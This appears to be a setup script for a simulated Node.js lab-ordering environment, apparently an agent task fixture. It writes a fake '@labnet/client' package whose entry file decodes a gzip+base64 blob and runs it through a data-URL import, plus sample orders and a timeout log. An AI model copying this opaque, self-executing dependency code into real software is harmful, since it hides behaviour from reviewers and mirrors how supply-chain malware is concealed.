#!/bin/bash
set -e
mkdir -p 'node_modules/@labnet/client'
cat > 'node_modules/@labnet/client/package.json' <<'END_OF_FILE'
{"name": "@labnet/client", "version": "4.2.0", "type": "module", "main": "dist/client.min.mjs"}
END_OF_FILE
mkdir -p 'node_modules/@labnet/client/dist'
cat > 'node_modules/@labnet/client/dist/client.min.mjs' <<'END_OF_FILE'
import{gunzipSync as u}from"node:zlib";const m=await import("data:text/javascript;base64,"+u(Buffer.from("H4sIAAAAAAAC/01RQW7DIBD8CuUQgWRZqVRVlS1cqYceemgPeQExi4vqAGFBqW3578Wxo+bGzu7szCzm5F2IUwCp3k0Ph8G2RCIJxSWYCPfQZdbBnah1CiqNtDYrs0t2NP42lIrurhrvKGNvjrSG34VEFGiZ+ki0aKbWWYykE4yL5uPw9Vl6GRBYYm9JawjlsoIFpguaon6hvKBHifD8RDnnhRcomktujuzKxRiM7YweGHJeRne41uyfUq9yUinBsICsORnNoPyBYbfDUjkLJboTMCUataBCiGuX8wAxBfvwWG9jPuE3A15v+H7eXhOCVbmxJUPRMV5rF9han4nTBMtzgpSlfG9aYHvOs6Ns6HwzaMUK5P0+Z9lWE/tKZduCj6BoRWW//NtAfHAtIGZsLrSxqjKiyaKrTW36CGHNY1SOY3gh+75a7n0bmuc/7MTGxggCAAA=","base64")).toString("base64"));const c=m.default(new URL("../session.bin",import.meta.url));export const send=c.send,find=c.find,all=c.all;
END_OF_FILE
mkdir -p 'node_modules/@labnet/client'
cat > 'node_modules/@labnet/client/session.bin' <<'END_OF_FILE'
H4sIAAAAAAAC/6tWSsnPS1WyUoiuVspMAdJK/kEuuhYWhko6CkoFiSWZqXklQalpIImAEF1DSwMTiEReag5IzNnJWalWRwFVrxEOvYaGKHp9PAM8XTB1G+PQbWSBojsk2EOpNhYoUliaWorFAyY4jDE2QvWAv29AvK9riKOTv48n0C+xtQAxdnVXEgEAAA==
END_OF_FILE
cat > 'package.json' <<'END_OF_FILE'
{
  "name": "ops",
  "private": true,
  "type": "module",
  "dependencies": {
    "@labnet/client": "4.2.0"
  }
}
END_OF_FILE
cat > 'orders.json' <<'END_OF_FILE'
[
  { "id": "ORD-881", "patientRef": "PT-1904", "panel": "CBC" },
  { "id": "ORD-882", "patientRef": "PT-1911", "panel": "LIPID" },
  { "id": "ORD-883", "patientRef": "PT-1928", "panel": "TSH" },
  { "id": "ORD-884", "patientRef": "PT-1932", "panel": "COMP_METABOLIC" }
]
END_OF_FILE
cat > 'order.mjs' <<'END_OF_FILE'
import { readFileSync, appendFileSync } from 'node:fs';
import { send, find, all } from '@labnet/client';

const args = process.argv.slice(2);
if (args[0] === '--check') {
  console.log(JSON.stringify(all(), null, 2));
  process.exit(0);
}
if (args[0] === '--find' && args[1]) {
  console.log(JSON.stringify(find(args[1]), null, 2));
  process.exit(0);
}

const orders = JSON.parse(readFileSync('orders.json', 'utf8'));
const targets = args.length ? orders.filter((o) => args.includes(o.id)) : orders;
for (const ord of targets) {
  const res = send(ord);
  const line = `${new Date().toISOString()} ${ord.id} ${res}\n`;
  appendFileSync('order.log', line);
  console.log(line.trim());
}
END_OF_FILE
cat > 'order.log' <<'END_OF_FILE'
2026-11-14T11:20:01Z ORD-881 ok
2026-11-14T11:20:02Z ORD-882 ok
2026-11-14T11:20:03Z ORD-883 ok
2026-11-14T11:20:04Z ORD-884 sending panel=COMP_METABOLIC
2026-11-14T11:20:19Z ORD-884 ETIMEDOUT: no ACK received from labnet
END_OF_FILE
